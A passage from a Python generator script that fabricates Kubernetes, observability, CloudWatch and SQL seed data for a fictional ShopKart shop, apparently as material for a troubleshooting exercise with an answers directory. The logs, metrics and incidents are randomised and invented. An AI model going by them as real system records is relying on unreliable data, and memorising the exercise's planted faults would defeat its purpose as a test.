            ("Warning", "FailedAttachVolume", "pod/prometheus-server-xxx", "AttachVolume.Attach failed for volume \"pvc-1a2b\" : rpc error: code = Internal desc = Could not attach volume: volume is in us-east-1a but instance is in us-east-1b"),
            ("Normal", "Nominated", "pod/recommender-xxx", "Pod should schedule on: nodeclaim/default-8x7kq"),
            ("Normal", "Launched", "nodeclaim/default-8x7kq", "Status condition transitioned, Type: Launched, Status: True"),
            ("Warning", "FailedDeployModel", "ingress/shopkart", "Failed deploy model due to AccessDenied: User is not authorized to perform: elasticloadbalancing:AddTags"),
            ("Normal", "Killing", "pod/catalog-service-xxx", "Stopping container catalog")]
    for i in range(int(600 * scale)):
        ty, rs, obj, m = R.choice(msgs)
        x = hexid(5)
        ev.append(f"{'shopkart' if 'node' not in obj else 'default':<11} {str(R.randint(1, 59)) + R.choice('sm'):<11} {ty:<9} {rs:<19} {obj.replace('xxx', x):<40} {m.replace('xxx', x)}")
    write_lines(f"{base}/kubectl-get-events.txt", ev)

    write_text(f"{base}/kubectl-describe-pod-cart-service.txt", f"""Name:             cart-service-6f8c9d7b5-k2x9p
Namespace:        shopkart
Priority:         0
Service Account:  cart-service
Node:             {nodes[3]}/10.0.31.77
Start Time:       Sat, 19 Dec 2026 10:02:11 +0000
Labels:           app.kubernetes.io/name=cart-service
                  pod-template-hash=6f8c9d7b5
Status:           Running
IP:               10.0.31.120
Controlled By:    ReplicaSet/cart-service-6f8c9d7b5
Containers:
  cart-service:
    Container ID:   containerd://{hexid(64)}
    Image:          {ACCOUNT}.dkr.ecr.us-east-1.amazonaws.com/cart-service:2.4.0
    Port:           8080/TCP
    State:          Waiting
      Reason:       CrashLoopBackOff
    Last State:     Terminated
      Reason:       Error
      Exit Code:    1
      Started:      Tue, 22 Dec 2026 09:58:01 +0000
      Finished:     Tue, 22 Dec 2026 09:58:09 +0000
    Ready:          False
    Restart Count:  47
    Limits:
      memory:  512Mi
    Requests:
      cpu:      250m
      memory:   256Mi
    Liveness:   http-get http://:8080/actuator/health/liveness delay=5s timeout=1s period=10s #success=1 #failure=3
    Readiness:  http-get http://:8080/actuator/health/readiness delay=5s timeout=1s period=10s #success=1 #failure=3
    Environment:
      SPRING_PROFILES_ACTIVE:  prod
      SPRING_DATA_REDIS_HOST:  <set to the key 'redis_host' of config map 'cart-config'>  Optional: false
      DB_PASSWORD:             <set to the key 'password' in secret 'cart-db'>  Optional: false
Conditions:
  Type              Status
  Initialized       True
  Ready             False
  ContainersReady   False
  PodScheduled      True
Events:
  Type     Reason     Age                    From     Message
  ----     ------     ----                   ----     -------
  Warning  Unhealthy  31m (x140 over 3d)     kubelet  Liveness probe failed: Get "http://10.0.31.120:8080/actuator/health/liveness": dial tcp 10.0.31.120:8080: connect: connection refused
  Normal   Pulled     6m (x47 over 3d)       kubelet  Container image "{ACCOUNT}.dkr.ecr.us-east-1.amazonaws.com/cart-service:2.4.0" already present on machine
  Warning  BackOff    2m13s (x1210 over 3d)  kubelet  Back-off restarting failed container cart-service in pod cart-service-6f8c9d7b5-k2x9p_shopkart
""")
    write_text(f"{base}/kubectl-logs-cart-service-previous.txt", """2026-12-22T09:58:01.112Z  INFO 1 --- [cart-service] [           main] c.s.cart.CartApplication                 : Starting CartApplication v2.4.0 using Java 21.0.5 with PID 1
2026-12-22T09:58:01.120Z  INFO 1 --- [cart-service] [           main] c.s.cart.CartApplication                 : The following 1 profile is active: "prod"
2026-12-22T09:58:07.871Z  WARN 1 --- [cart-service] [           main] ConfigServletWebServerApplicationContext : Exception encountered during context initialization - cancelling refresh attempt: org.springframework.beans.factory.UnsatisfiedDependencyException: Error creating bean with name 'cartRepository': Unsatisfied dependency expressed through constructor parameter 0
2026-12-22T09:58:08.002Z ERROR 1 --- [cart-service] [           main] o.s.b.d.LoggingFailureAnalysisReporter   :

***************************
APPLICATION FAILED TO START
***************************

Description:

Failed to bind properties under 'spring.data.redis.port' to java.lang.Integer:

    Property: spring.data.redis.port
    Value: "6379 "
    Origin: System Environment Property "SPRING_DATA_REDIS_PORT"
    Reason: failed to convert java.lang.String to java.lang.Integer (caused by java.lang.NumberFormatException: For input string: "6379 ")

Action:

Update your application's configuration
""")
    write_text(f"{base}/kubectl-top-pods.txt", "NAMESPACE   NAME                                   CPU(cores)   MEMORY(bytes)\n" + "".join(
        f"shopkart    {a}-{hexid(9)}-{hexid(5):<10} {R.randint(2, 900)}m{'':<9} {R.randint(80, 1900)}Mi\n" for a in ns_apps["shopkart"] for _ in range(3)))
    write_text(f"{base}/kubectl-get-nodes.txt", "NAME                           STATUS     ROLES    AGE   VERSION\n" + "".join(
        f"{n:<30} {'NotReady' if i == 5 else 'Ready':<10} <none>   {R.randint(1, 60)}d   v1.31.{R.choice([2, 3])}-eks-{hexid(7)}\n" for i, n in enumerate(nodes)))


# =====================================================================
# OBSERVABILITY data
# =====================================================================
def gen_obs(scale):
    base = "shopkart-rootfs/srv/observability/snapshots"
    # Prometheus exposition snapshot
    L = ["# HELP http_server_requests_seconds Duration of HTTP server request handling",
         "# TYPE http_server_requests_seconds histogram"]
    buckets = [0.005, 0.01, 0.025, 0.05, 0.1, 0.25, 0.5, 1, 2.5, 5, 10]
    for uri in ["/api/v1/orders", "/api/v1/products", "/api/v1/cart", "/api/v1/products/{id}", "/actuator/health"]:
        for status in ["200", "404", "500"]:
            total = R.randint(1000, 900000) if status == "200" else R.randint(10, 5000)
            cum = 0
            for b in buckets:
                cum = min(total, cum + int(total * R.uniform(0.02, 0.3)))
                L.append(f'http_server_requests_seconds_bucket{{application="shopkart-order",method="GET",status="{status}",uri="{uri}",le="{b}"}} {cum}')
            L.append(f'http_server_requests_seconds_bucket{{application="shopkart-order",method="GET",status="{status}",uri="{uri}",le="+Inf"}} {total}')
            L.append(f'http_server_requests_seconds_count{{application="shopkart-order",method="GET",status="{status}",uri="{uri}"}} {total}')
            L.append(f'http_server_requests_seconds_sum{{application="shopkart-order",method="GET",status="{status}",uri="{uri}"}} {total * R.uniform(0.01, 0.4):.3f}')
    L += ["# HELP jvm_memory_used_bytes The amount of used memory", "# TYPE jvm_memory_used_bytes gauge"]
    for area, idn in [("heap", "G1 Eden Space"), ("heap", "G1 Old Gen"), ("nonheap", "Metaspace"), ("nonheap", "CodeCache")]:
        L.append(f'jvm_memory_used_bytes{{application="shopkart-order",area="{area}",id="{idn}"}} {R.randint(10 ** 7, 3 * 10 ** 9)}')
    L += ["# HELP hikaricp_connections_active Active connections", "# TYPE hikaricp_connections_active gauge",
          'hikaricp_connections_active{application="shopkart-order",pool="HikariPool-1"} 20',
          'hikaricp_connections_pending{application="shopkart-order",pool="HikariPool-1"} 187',
          "# HELP node_filesystem_avail_bytes Filesystem space available", "# TYPE node_filesystem_avail_bytes gauge",
          'node_filesystem_avail_bytes{device="/dev/nvme0n1p1",fstype="xfs",mountpoint="/"} 2.0401094656e+10',
          'node_filesystem_avail_bytes{device="/dev/nvme1n1p1",fstype="xfs",mountpoint="/var"} 0',
          'node_filesystem_size_bytes{device="/dev/nvme1n1p1",fstype="xfs",mountpoint="/var"} 1.073741824e+11',
          "# HELP node_cpu_seconds_total Seconds the CPUs spent in each mode.", "# TYPE node_cpu_seconds_total counter"]
    for cpu in range(4):
        for mode in ["idle", "user", "system", "iowait", "steal", "irq", "softirq", "nice"]:
            L.append(f'node_cpu_seconds_total{{cpu="{cpu}",mode="{mode}"}} {R.uniform(100, 9e6):.2f}')
    L += ["# HELP up 1 if the target is up", "# TYPE up gauge"]
    write_lines(f"{base}/metrics-snapshot.prom", L)

    # X-Ray-ish trace segments (one JSON per line)
    segs = []
    for t in rand_times(int(1500 * scale), START + dt.timedelta(days=13), START + dt.timedelta(days=14)):
        tid = f"1-{format(epoch(t), 'x')}-{hexid(24)}"
        dur = R.lognormvariate(-2, 0.8)
        fault = in_win(t, DB_OUTAGE) or R.random() < 0.01
        if fault:
            dur = 30 + R.random()
        st = epoch(t) + t.microsecond / 1e6
        seg = {"trace_id": tid, "id": hexid(16), "name": "shopkart-order", "start_time": round(st, 3), "end_time": round(st + dur, 3),
               "http": {"request": {"method": "POST", "url": f"https://{DOMAIN}/api/v1/orders"}, "response": {"status": 504 if fault else 201}},
               "fault": fault, "error": False, "origin": "AWS::EKS::Container",
               "subsegments": [
                   {"id": hexid(16), "name": "shopkart-db.cluster-abc123.us-east-1.rds.amazonaws.com", "namespace": "remote",
                    "start_time": round(st + 0.002, 3), "end_time": round(st + (30 if fault else dur * 0.6), 3),
                    "sql": {"database_type": "PostgreSQL", "url": "jdbc:postgresql://shopkart-db:5432/shopkart"}, "fault": fault},
                   {"id": hexid(16), "name": "payment-service", "namespace": "remote", "start_time": round(st + dur * 0.6, 3),
                    "end_time": round(st + dur * 0.95, 3), "http": {"response": {"status": 200}}}]}
        segs.append(json.dumps(seg))
    write_lines(f"{base}/xray-segments.ndjson", segs)

    # CloudWatch Logs Insights-style export
    cw = []
    for t in rand_times(int(5000 * scale), START + dt.timedelta(days=13), START + dt.timedelta(days=15)):
        lat = round(R.lognormvariate(3.5, 0.7))
        st = R.choices([200, 201, 400, 401, 404, 500, 504], [70, 10, 3, 5, 5, 4, 3])[0]
        if in_win(t, DB_OUTAGE):
            st, lat = R.choice([500, 504, 504]), 30000
        cw.append(json.dumps({"@timestamp": iso(t), "@logStream": f"order-service-{hexid(10)}", "level": "ERROR" if st >= 500 else "INFO",
                              "service": "order-service", "path": R.choice(["/api/v1/orders", "/api/v1/orders/{id}", "/api/v1/cart"]),
                              "status": st, "latency_ms": lat, "traceId": hexid(32), "userId": R.choice(USERS)}))
    write_lines(f"{base}/cloudwatch-logs-export.ndjson", cw)


# =====================================================================
# RDS seed SQL
# =====================================================================
def gen_sql(scale):
    for dialect in ("postgres", "mysql"):
        ai = "SERIAL PRIMARY KEY" if dialect == "postgres" else "INT AUTO_INCREMENT PRIMARY KEY"
        ts = "TIMESTAMP" if dialect == "postgres" else "DATETIME"
        lines = [f"-- ShopKart schema + seed data ({dialect}). Load with:",
                 "--   psql -h <endpoint> -U admin -d shopkart -f seed-postgres.sql" if dialect == "postgres"
                 else "--   mysql -h <endpoint> -u admin -p shopkart < seed-mysql.sql",
                 "DROP TABLE IF EXISTS order_items;", "DROP TABLE IF EXISTS orders;", "DROP TABLE IF EXISTS products;", "DROP TABLE IF EXISTS users;",
                 f"CREATE TABLE users (id {ai}, email VARCHAR(200) UNIQUE NOT NULL, full_name VARCHAR(200), city VARCHAR(80), created_at {ts} NOT NULL);",
                 f"CREATE TABLE products (id {ai}, sku VARCHAR(40) UNIQUE NOT NULL, name VARCHAR(200) NOT NULL, category VARCHAR(60), price DECIMAL(10,2) NOT NULL, stock INT NOT NULL DEFAULT 0);",
                 f"CREATE TABLE orders (id {ai}, user_id INT NOT NULL REFERENCES users(id), status VARCHAR(20) NOT NULL, total DECIMAL(10,2) NOT NULL, created_at {ts} NOT NULL);",
                 f"CREATE TABLE order_items (id {ai}, order_id INT NOT NULL REFERENCES orders(id), product_id INT NOT NULL REFERENCES products(id), qty INT NOT NULL, unit_price DECIMAL(10,2) NOT NULL);",
                 "CREATE INDEX idx_orders_user ON orders(user_id);"]
        r = random.Random(7)
        nu, np_, no = 500, 200, int(3000 * scale)
        for i in range(1, nu + 1):
            f, l = r.choice(FIRST), r.choice(LAST)
            lines.append(f"INSERT INTO users (email, full_name, city, created_at) VALUES ('{f.lower()}.{l.lower()}{i}@example.com', '{f} {l}', '{r.choice(CITIES)}', '2026-{r.randint(1, 11):02d}-{r.randint(1, 28):02d} 10:00:00');")
        cats = {"Electronics": ["Wireless Mouse", "USB-C Hub", "4K Monitor", "Mechanical Keyboard", "Noise Cancelling Headphones"],
                "Home": ["Air Fryer", "Coffee Maker", "Desk Lamp", "Electric Kettle"], "Sports": ["Yoga Mat", "Running Shoes", "Dumbbell Set"],
                "Fashion": ["Backpack", "Leather Wallet", "Sunglasses"]}
        prices = []
        for i in range(1, np_ + 1):
            c = r.choice(list(cats))
            pr = round(r.uniform(5, 800), 2)
            prices.append(pr)
            lines.append(f"INSERT INTO products (sku, name, category, price, stock) VALUES ('SKU-{i:05d}', '{r.choice(cats[c])} {r.choice(['Pro', 'Lite', 'Max', 'Mini', 'X'])}', '{c}', {pr}, {r.randint(0, 500)});")
        for i in range(1, no + 1):
            lines.append(f"INSERT INTO orders (user_id, status, total, created_at) VALUES ({r.randint(1, nu)}, '{r.choice(['PENDING', 'PAID', 'SHIPPED', 'DELIVERED', 'CANCELLED'])}', {round(r.uniform(5, 900), 2)}, '2026-12-{r.randint(1, 22):02d} {r.randint(0, 23):02d}:{r.randint(0, 59):02d}:00');")
        for i in range(1, no + 1):
            for _ in range(r.randint(1, 3)):
                p = r.randint(1, np_)
                lines.append(f"INSERT INTO order_items (order_id, product_id, qty, unit_price) VALUES ({i}, {p}, {r.randint(1, 4)}, {prices[p - 1]});")
        write_lines(f"shopkart-rootfs/opt/shopkart/db/seed-{dialect}.sql", lines)


# =====================================================================
def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--scale", type=float, default=1.0, help="multiplier for number of log lines (default 1.0)")
    ap.add_argument("--only", default="linux,find,aws,k8s,obs,sql,dist", help="comma list: linux,find,aws,k8s,obs,sql,dist")
    a = ap.parse_args()
    only = set(a.only.split(","))
    t0 = time.time()
    manifest = ROOT / "generators" / ".generated-files.txt"
    if manifest.exists():                     # remove our previous output so reruns never leave stale files
        removed = 0
        for rel in manifest.read_text(encoding="utf-8").splitlines():
            f = ROOT / rel
            if rel and (f.is_file() or f.is_symlink()):
                f.unlink()
                removed += 1
        print(f"removed {removed} files from the previous run")
    before = {q for q in ROOT.joinpath(FS).rglob("*")} | {q for q in ROOT.joinpath("answers").rglob("*")}

    def section(name, fn, *args):
        R.seed(f"shopkart-{name}")            # each section has its own deterministic stream
        fn(*args)
    if "linux" in only:
        section("nginx", gen_nginx, a.scale)
        section("spring", gen_spring, a.scale)
        section("system", gen_system_logs, a.scale)
        section("db", gen_db_logs, a.scale)
        section("apps", gen_app_logs, a.scale)
        section("data", gen_linux_data, a.scale)
    if "find" in only:
        section("find", gen_find_playground, a.scale)
    if "aws" in only:
        section("aws", gen_aws, a.scale)
    if "sql" in only:
        section("sql", gen_sql, a.scale)
    if "k8s" in only:
        section("k8s", gen_k8s, a.scale)
    if "obs" in only:
        section("obs", gen_obs, a.scale)
    if "dist" in only:
        sys.path.insert(0, str(Path(__file__).resolve().parent))
        import gen_distributed
        gen_distributed.run(ROOT, a.scale, STATS)
    after = {q for q in ROOT.joinpath(FS).rglob("*")} | {q for q in ROOT.joinpath("answers").rglob("*")}
    created = sorted(str(q.relative_to(ROOT)).replace(os.sep, "/") for q in after - before if q.is_file() or q.is_symlink())
    old_list = manifest.read_text(encoding="utf-8").splitlines() if manifest.exists() else []
    # files rewritten in place keep their name; union keeps the manifest complete across partial (--only) runs
    keep = sorted(set(created) | {r for r in old_list if (ROOT / r).exists()} | {r for r, _ in STATS if (ROOT / r.split(" (")[0]).is_file()})
    manifest.write_text("\n".join(keep) + "\n", encoding="utf-8", newline="\n")
    w = max(len(s[0]) for s in STATS)
    for rel, n in STATS:
        print(f"  {rel:<{w}}  {n:>9,} lines")
    print(f"\nDone in {time.time() - t0:.1f}s. Files are under {ROOT}")


if __name__ == "__main__":
    main()
